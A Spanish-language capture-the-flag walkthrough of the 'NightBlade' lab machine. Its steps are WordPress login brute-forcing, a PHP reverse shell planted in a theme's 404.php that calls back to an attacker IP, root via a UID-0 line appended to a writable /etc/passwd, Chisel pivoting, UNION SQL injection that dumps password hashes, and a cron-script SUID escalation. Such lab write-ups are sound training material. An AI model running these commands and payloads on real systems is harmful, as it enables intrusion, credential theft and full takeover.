
## Enumeración

Comenzamos enumerando los puertos de la máquina objetivo utilizando **scapot**, una herramienta de escaneo de puertos desarrollada en Rust, disponible en mi repositorio de GitHub:

```bash
scapot -t 172.18.0.2 -m top -b
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng.png" style="max-width:100%; border-radius:8px;">

El resultado muestra que solo el puerto **80/TCP** está abierto, el cual está siendo utilizado por **Apache HTTP Server**.

A continuación, utilizamos **Nmap** para realizar una enumeración más exhaustiva del puerto 80 y obtener información adicional sobre la versión del servicio y posibles vulnerabilidades:

```bash
nmap -p80 -Pn -n -sVC --min-rate 5000 -sS 172.18.0.2 -vvv

PORT   STATE SERVICE REASON         VERSION
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.58 ((Ubuntu))
| http-robots.txt: 2 disallowed entries
| /wp/wp-admin/
|_4c334d7a5933497a6445417662476c7a644335306558513d0a
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: NightBlade Gaming \xE2\x80\x94 Terminal
| http-methods:
|_  Supported Methods: GET POST OPTIONS HEAD
MAC Address: 3E:7A:10:9F:B9:29 (Unknown)
```

| Flag | Descripción |
|---|---|
| `-p80` | Escanea solo el puerto 80 |
| `-Pn` | Omite el descubrimiento de host (sin ping) |
| `-n` | Sin resolución DNS |
| `-sVC` | Detecta la versión del servicio y ejecuta scripts por defecto |
| `--min-rate 5000` | Envía al menos 5000 paquetes por segundo |
| `-sS` | Escaneo SYN (sigiloso) |
| `-vvv` | Máxima verbosidad |

El resultado revela información relevante: el título de la página es **NightBlade Gaming — Terminal**. El archivo `robots.txt` expone dos entradas: `/wp/wp-admin/`, que confirma la presencia de una instalación de **WordPress** en la ruta `/wp`, y la cadena `4c334d7a5933497a6445417662476c7a644335306558513d0a`, que parece estar codificada, posiblemente en **hexadecimal**. Procedemos a revisar el servidor web para obtener más información.

<img src="/budahacksecurity/uploads/md_images/nightblade/ng3.png" style="max-width:100%; border-radius:8px;">

Al interactuar con la página de la terminal web, encontramos una pista: **[ERRNO 13] Permission denied — Hint: check the server rules, and remember not everything is in plain text**. Esto confirma que existe contenido codificado.

Procedemos a enumerar los directorios del servidor web utilizando **ffuf**:

```bash
ffuf -ic -c -w /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt:FUZZ -u http://172.18.0.2/FUZZ -e .txt .php .html .py .env .db
```

Salida:

```
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://172.18.0.2/FUZZ
 :: Wordlist         : FUZZ: /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt
 :: Extensions       : .txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

                        [Status: 200, Size: 9733, Words: 2364, Lines: 153, Duration: 1ms]
wp                      [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 0ms]
robots.txt              [Status: 200, Size: 99, Words: 4, Lines: 4, Duration: 0ms]
```

Los resultados solo confirman lo que ya habíamos descubierto: el archivo `robots.txt` y la ruta `/wp`. No se encontraron directorios o archivos adicionales de interés.

---

## Decodificando la Cadena Hexadecimal

Retomando la cadena encontrada durante el escaneo de Nmap, procedemos a analizarla. Confirmamos que utiliza **doble codificación**: primero en **hexadecimal**, y luego en **Base64**. La decodificamos de la siguiente manera:

```bash
# First, decode the hexadecimal
echo "4c334d7a5933497a6445417662476c7a644335306558513d0a" | xxd -r -p

# Then decode the resulting Base64
echo "4c334d7a5933497a6445417662476c7a644335306558513d0a" | xxd -r -p | base64 -d
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng4.png" style="max-width:100%; border-radius:8px;">

Descargamos el archivo a nuestra máquina utilizando **curl**:

```bash
curl -LO http://172.18.0.2/s3cr3t@/list.txt
```

| Flag | Descripción |
|---|---|
| `-L` | Sigue las redirecciones |
| `-O` | Guarda el archivo con su nombre original |

Verificamos el contenido del archivo para confirmar que se trata de una wordlist:

```bash
cat list.txt | tail -5
```

```
crypt
relic
sigil
glyph
rune
```

Confirmamos que el archivo es una **wordlist personalizada** que utilizaremos más adelante para realizar un ataque de fuerza bruta.

---

## Enumeración de WordPress

Antes de usar WPScan, enumeramos el autor del blog directamente desde el navegador visitando `http://172.18.0.2/wp/?author=1`, lo cual revela que el autor de las publicaciones es **krav0**. Ahora contamos con un nombre de usuario válido para utilizar en un ataque de fuerza bruta.

<img src="/budahacksecurity/uploads/md_images/nightblade/ng5.png" style="max-width:100%; border-radius:8px;">

Procedemos a confirmar el usuario y recopilar más información con **WPScan**:

```bash
wpscan --url http://172.18.0.2/wp --enumerate u

_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

         WordPress Security Scanner by the WPScan Team
                         Version 3.8.28

       @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
_______________________________________________________________
[i] User(s) Identified:
[+] krav0
```

WPScan confirma el hallazgo:

- Usuario identificado: **krav0**

Con el nombre de usuario `krav0` y la wordlist personalizada `list.txt` descargada anteriormente, procedemos a realizar un ataque de fuerza bruta contra el panel de inicio de sesión de WordPress.

**ForceWeb**

```bash
forceweb -u http://172.18.0.2/wp/wp-login.php -w list.txt --usuario krav0 -f "The password you entered for the username" -p log -P pwd
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng6.png" style="max-width:100%; border-radius:8px;">

> Realizamos el ataque de fuerza bruta contra el panel de inicio de sesión de WordPress utilizando **forceweb**, una herramienta de fuerza bruta para formularios web desarrollada en Rust, creada por mí y disponible en mi repositorio de GitHub.

Utilizando el usuario `krav0` enumerado previamente y la wordlist personalizada `list.txt` obtenida de la máquina, recuperamos las credenciales:

- **Usuario:** `krav0`
- **Contraseña:** `voidwalker`

**Hydra**

```bash
hydra -l krav0 -P list.txt 172.18.0.2 http-post-form "/wp/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:The password you entered for the username"
```

```bash
[80][http-post-form] host: 172.18.0.2   login: krav0   password: voidwalker
```

---

## Explotación

Una vez dentro del panel de administración de WordPress, navegamos a **Apariencia → Editor de temas** y localizamos el archivo `404.php`.

Reemplazamos su contenido con una reverse shell en PHP de **pentestmonkey**, disponible en: `https://github.com/pentestmonkey/php-reverse-shell`

Antes de guardar, editamos los parámetros de conexión dentro del script:

```php
$ip = '172.17.0.1';   // Our attacker IP
$port = 1234;
```

Actualizamos el archivo haciendo clic en **"Update File"**.

<img src="/budahacksecurity/uploads/md_images/nightblade/ng7.png" style="max-width:100%; border-radius:8px;">

A continuación, configuramos un listener con `rustcat`:

```bash
rustcat -lp 1234
```

Para forzar a WordPress a cargar el archivo `404.php`, provocamos un error de página no encontrada accediendo a una URL inválida:

```
http://172.17.0.2/wp/?author=999999
```

Esto redirige automáticamente a la plantilla `404.php`, ejecutando nuestra reverse shell.

Recibimos la conexión en nuestro listener:

<img src="/budahacksecurity/uploads/md_images/nightblade/ng8.png" style="max-width:100%; border-radius:8px;">

---

## Post-Explotación — Enumeración para Escalada de Privilegios

Con acceso al servidor, comenzamos a enumerar el sistema en busca de vectores de escalada de privilegios.

```
(rustcat) www-data@dbb759746506:/tmp$ ./MaxPrivilege.sh

███╗   ███╗ █████╗ ██╗  ██╗
████╗ ████║██╔══██╗╚██╗██╔╝
██╔████╔██║███████║ ╚███╔╝
██║╚██╔╝██║██╔══██║ ██╔██╗
██║ ╚═╝ ██║██║  ██║██╔╝ ██╗
╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝

██████╗ ██████╗ ██╗██╗   ██╗██╗██╗     ███████╗ ██████╗ ███████╗
██╔══██╗██╔══██╗██║██║   ██║██║██║     ██╔════╝██╔════╝ ██╔════╝
██████╔╝██████╔╝██║██║   ██║██║██║     █████╗  ██║  ███╗█████╗
██╔═══╝ ██╔══██╗██║╚██╗ ██╔╝██║██║     ██╔══╝  ██║   ██║██╔══╝
██║     ██║  ██║██║ ╚████╔╝ ██║███████╗███████╗╚██████╔╝███████╗
╚═╝     ╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═╝╚══════╝╚══════╝ ╚═════╝ ╚══════╝

  ══════════════════════════════════════════════════════════
        Privilege Escalation & Enumeration Framework
  ══════════════════════════════════════════════════════════

  Author  :  Buda-sys
  Version :  1.0
  Host    :  dbb759746506
  User    :  www-data
  Date    :  2026-03-17 14:19:41

  ══════════════════════════════════════════════════════════


   +------------------------------------+
   |          MaxPriv - Menu            |
   +------------------------------------+
   [1] Full Scan
   [2] Scan by category
   [3] View risk score
   [4] Generate Report
   [5] Exit

   +-------------------------------------+

  MaxPriv>> 2

 +------------------------------------------+
  [LOW]    [a] Config file permissions
  [LOW]    [b] Environment variables
  [MED]    [c] System cronjobs
  [MED]    [d] Running services
  [HIGHT]  [e] SUID / SGID binaries
  [HIGHT]  [f] Capabilities
  [CRIT]   [g] Sudo without password
  [CRITIC] [h] Outdated kernel
           [0] Back
 +-------------------------------------------+

  MaxPriv>> a

  [*] Checking file permissions...
  [OK]   [v] /etc/sudoers -> no access
  [CRIT] [x] /etc/passwd -> WRITABLE >> possible escalation!
  [OK]   [v] /etc/crontab -> no access
  [OK]   [v] /etc/ssh/sshd_config -> no access
  [OK]   [v] /root/.ssh/id_rsa -> no access
  [OK]   [v] /etc/cron.d/ -> no access
  [OK]   [v] /root/.bash_history -> no access
  [LOW]  [+] /etc/environment -> readable
  [LOW]  [+] /etc/hosts -> readable
  [LOW]  [+] /etc/profile -> readable
  [LOW]  [+] /etc/bash.bashrc -> readable
  [LOW]  [+] /etc/hostname -> readable
```

Al revisar los permisos de los archivos de configuración del sistema, la herramienta detecta que **/etc/passwd** tiene permisos de escritura para `www-data`, es decir, cuenta con permisos **666**. Confirmamos esto manualmente: el archivo permite acceso de lectura y escritura para cualquier usuario del sistema. Esto nos permite agregar un nuevo usuario con UID 0 (root) directamente al archivo, obteniendo acceso root sin necesidad de conocer la contraseña actual de root.

```bash
(rustcat) www-data@001988e20188:/$ ls -la /etc/passwd

-rw-rw-rw- 1 root root 1532 Mar 16 21:12 /etc/passwd
```

---

## Explotación — Escalada de Privilegios vía /etc/passwd

En Linux, `/etc/passwd` admite hashes de contraseña en su segundo campo por razones de compatibilidad histórica. Si ese campo contiene un hash válido, el sistema lo utiliza para la autenticación. Esto nos permite agregar un usuario con **UID 0** (root) y una contraseña que nosotros controlamos.

**Generar el hash con OpenSSL:**

```bash
/tmp$ openssl passwd -1 -salt hola hack

$1$hola$he..bSODp9EHID0Yxn8Uv0
```

**Insertar el usuario en /etc/passwd:**

```bash
echo 'user1:$1$hola$he..bSODp9EHID0Yxn8Uv0:0:0:root:/root:/bin/bash' >> /etc/passwd
```

**Verificar que la entrada sea correcta:**

```bash
grep user1 /etc/passwd

# user1:HASH:0:0:root:/root:/bin/bash
```

**Autenticarse como el nuevo usuario:**

<img src="/budahacksecurity/uploads/md_images/nightblade/ng9.png" style="max-width:100%; border-radius:8px;">

| Campo | Valor | Descripción |
|---|---|---|
| `user1` | nombre de usuario | Usuario creado |
| `$1$15jsEjCR$...` | hash MD5 | Contraseña `hola123` |
| `0` | UID | Equivalente a root |
| `0` | GID | Grupo root |
| `root` | comentario | Informativo |
| `/root` | home | Directorio home de root |
| `/bin/bash` | shell | Shell interactiva |

El sistema lee `/etc/passwd` línea por línea y, al encontrar el UID 0, otorga privilegios de root sin importar el nombre de usuario.

---

## Máquina Interna

Observamos que la máquina comprometida está conectada a otro segmento de red interno al cual no podemos acceder directamente.

```
root@dbb759746506:/tmp# ifconfig
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 172.17.0.2  netmask 255.255.0.0  broadcast 172.17.255.255
        ether 9a:d8:eb:92:45:38  txqueuelen 0  (Ethernet)
        ...

eth1: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.10.10.2  netmask 255.255.254.0  broadcast 10.10.11.255
        ether c2:76:67:88:cd:e1  txqueuelen 0  (Ethernet)
        ...

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        ...
```

Enumeramos los hosts activos:

```bash
root@7948c0ea3a6e:/# for i in $(seq 1 254); do ping -c1 -W1 10.10.10.$i &>/dev/null && echo "[+] Active host -> 10.10.10.$i" & done 2>/dev/null; wait 2>/dev/null
```

```
[+] Active host -> 10.10.10.3
[+] Active host -> 10.10.10.2
```

Encontramos el host **10.10.10.3**.

---

## Pivoting con Chisel

Utilizaremos Chisel para que la máquina comprometida actúe como host de pivote.

**Máquina víctima:**

```bash
root@dbb759746506:/tmp# ./chisel server -v -p 4444 --socks5
2026/03/17 15:00:20 server: Fingerprint s4pME7EeZVxudqIMETAdfLuQCQ7iTdFtGmYeIbhkJtI=
2026/03/17 15:00:20 server: Listening on http://0.0.0.0:4444
```

**Máquina atacante:**

```bash
./chisel client -v 172.17.0.2:4444 socks
2026/03/17 15:01:06 client: Connecting to ws://172.17.0.2:4444
2026/03/17 15:01:06 client: tun: proxy#127.0.0.1:1080=>socks: Listening
2026/03/17 15:01:06 client: tun: Bound proxies
2026/03/17 15:01:06 client: Handshaking...
2026/03/17 15:01:06 client: Sending config
2026/03/17 15:01:06 client: Connected (Latency 337.969µs)
2026/03/17 15:01:06 client: tun: SSH connected
```

El túnel SSH está activo y estamos conectados al segmento interno. Utilizaremos Nmap para enumerar los hosts activos.

Primero, editamos **/etc/proxychains.conf**:

```
tail -f /etc/proxychains.conf
#       proxy types: http, socks4, socks5, raw
#         * raw: The traffic is simply forwarded to the proxy without modification.
#        ( auth types supported: "basic"-http  "user/pass"-socks )
#
[ProxyList]
# add proxy here ...
# meanwhile
# defaults set to "tor"
#socks4     127.0.0.1 9050
socks5 127.0.0.1 1080
```

Con proxychains configurado, enumeramos los puertos de la máquina interna:

```bash
proxychains scapot -t 10.10.10.3 -m top -b
```

```
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/libproxychains4.so
[proxychains] DLL init: proxychains-ng 4.17

[+] Valid IP address -> 10.10.10.3
=== Scanning Top 90 ports ===

[+] Port 22     | SSH  | SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.13
[+] Port 80     | HTTP | Apache/2.4.52 (Ubuntu)

═══════════════════════════════════════════════════
 Scan completed | 2 open port(s)
═══════════════════════════════════════════════════
  ► 22  │ SSH  │ SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.13
  ► 80  │ HTTP │ Apache/2.4.52 (Ubuntu)
═══════════════════════════════════════════════════
 Detected OS │ Linux/Unix
═══════════════════════════════════════════════════
```

Tenemos los puertos 80 y 22 abiertos. Utilizamos scripts NSE de Nmap para obtener más información:

```bash
proxychains nmap -Pn -sT -T4 -p22,80 -sCV 10.10.10.3
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 ee:f6:33:7f:c0:d9:1c:5e:d0:e1:70:12:05:07:cc:fb (ECDSA)
|_  256 fc:5e:28:da:c7:16:cc:27:60:db:8e:6a:c0:8b:96:6a (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

No se encontró información adicional relevante.

<img src="/budahacksecurity/uploads/md_images/nightblade/ng10.png" style="max-width:100%; border-radius:8px;">

> Puedes configurar FoxyProxy o los proxies del navegador para acceder a la red interna, o hacerlo desde la terminal con **proxychains firefox 10.10.10.3**.

El puerto 80 muestra la página por defecto de Apache2.

Enumeramos los directorios accesibles:

```
───────────────────────────────────────────────────
  Scan completed in 3s — 1 result(s)

  URL                                             CODE     SIZE
  ────────────────────────────────────────────────────────────
  http://10.10.10.3/index.php                      200     6573B
```

Encontramos un `index.php`.

<img src="/budahacksecurity/uploads/md_images/nightblade/ng11.png" style="max-width:100%; border-radius:8px;">

Observamos que la aplicación web está conectada a una base de datos interna.

<img src="/budahacksecurity/uploads/md_images/nightblade/ng12.png" style="max-width:100%; border-radius:8px;">

---

## Inyección SQL Basada en UNION

Dado que la aplicación web utiliza una base de datos, procedemos a probar inyección SQL basada en UNION:

```
' UNION SELECT 1,2,3,4-- -
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng13.png" style="max-width:100%; border-radius:8px;">

Confirmamos que la base de datos devuelve 4 columnas. Al intentar con 5 columnas obtenemos un error, lo que indica que no hay columnas adicionales.

El siguiente paso es enumerar la versión del servidor MySQL:

```
' UNION SELECT 1,2,@@version,4-- -
```

Versión:

```
8.0.45-0ubuntu0.22.04.1
```

Con la versión identificada, enumeramos las bases de datos disponibles:

```
' UNION SELECT 1,2,schema_name,4 FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng14.png" style="max-width:100%; border-radius:8px;">

Observamos que, además de las bases de datos por defecto del servidor, existe una llamada **nightblade_internal**. Para confirmar que es la utilizada por la aplicación web, ejecutamos:

```
' UNION SELECT 1,2,database(),4-- -
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng15.png" style="max-width:100%; border-radius:8px;">

Con la base de datos confirmada, enumeramos sus tablas:

```
' UNION SELECT 1,2,TABLE_NAME,4 FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='nightblade_internal'-- -
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng16.png" style="max-width:100%; border-radius:8px;">

Ahora enumeramos las columnas para identificar qué tabla contiene nombres de usuario y contraseñas:

```
' UNION SELECT 1,2,COLUMN_NAME,4 FROM INFORMATION_SCHEMA.COLUMNS WHERE table_name='employees'-- -
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng17.png" style="max-width:100%; border-radius:8px;">

Encontramos la tabla que contiene los usuarios y sus hashes de contraseña:

```
' UNION SELECT 1,2,username,password_hash FROM nightblade_internal.employees-- -
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng18.png" style="max-width:100%; border-radius:8px;">

Con los usuarios y sus hashes obtenidos, utilizamos John the Ripper para crackearlos.

Creamos la lista de hashes:

<img src="/budahacksecurity/uploads/md_images/nightblade/ng19.png" style="max-width:100%; border-radius:8px;">

**John The Ripper:**

```bash
john --wordlist=/usr/share/dict/rockyou.txt --format=Raw-MD5 hash.txt

dragon           (?)
password123      (?)
voidwalker       (?)
```

Con las contraseñas crackeadas y los nombres de usuario obtenidos, construimos nuestra lista de contraseñas y realizamos un ataque de fuerza bruta:

<img src="/budahacksecurity/uploads/md_images/nightblade/ng20.png" style="max-width:100%; border-radius:8px;">

Nos conectamos vía SSH:

```bash
proxychains ssh nightblade@10.10.10.3
password: dragon
```

---

## Escalada de Privilegios

Ejecutamos **pspy64** para monitorear los procesos en ejecución. Primero, lo transferimos desde nuestra máquina atacante al host interno:

<img src="/budahacksecurity/uploads/md_images/nightblade/ng21.png" style="max-width:100%; border-radius:8px;">

Una vez que la herramienta está en ejecución, observamos que un script `.sh` se ejecuta como root cada minuto:

<img src="/budahacksecurity/uploads/md_images/nightblade/ng22.png" style="max-width:100%; border-radius:8px;">

Verificamos los permisos del script:

```bash
nightblade@3f0ae8fcfe9c:/tmp$ ls -la /bin/bash /opt/scripts/check.sh

-rwxr-xr-x 1 root root      1396520 Mar 14  2024 /bin/bash
-rwxrwxr-x 1 root nightblade    160 Mar 10 13:54 /opt/scripts/check.sh
```

El script tiene permisos de escritura para el grupo `nightblade`. Esta es una mala configuración crítica: cualquier usuario del sistema que pertenezca a ese grupo puede sobrescribir este archivo y escalar a root.

Agregamos el comando **`chmod u+s /bin/bash`** al script para establecer el bit SUID en bash:

```bash
echo 'chmod u+s /bin/bash' >> /opt/scripts/check.sh
```

<img src="/budahacksecurity/uploads/md_images/nightblade/ng23.png" style="max-width:100%; border-radius:8px;">

Después de esperar a que se ejecute el cronjob, obtenemos acceso root:

```bash
bash -p
whoami
# root
```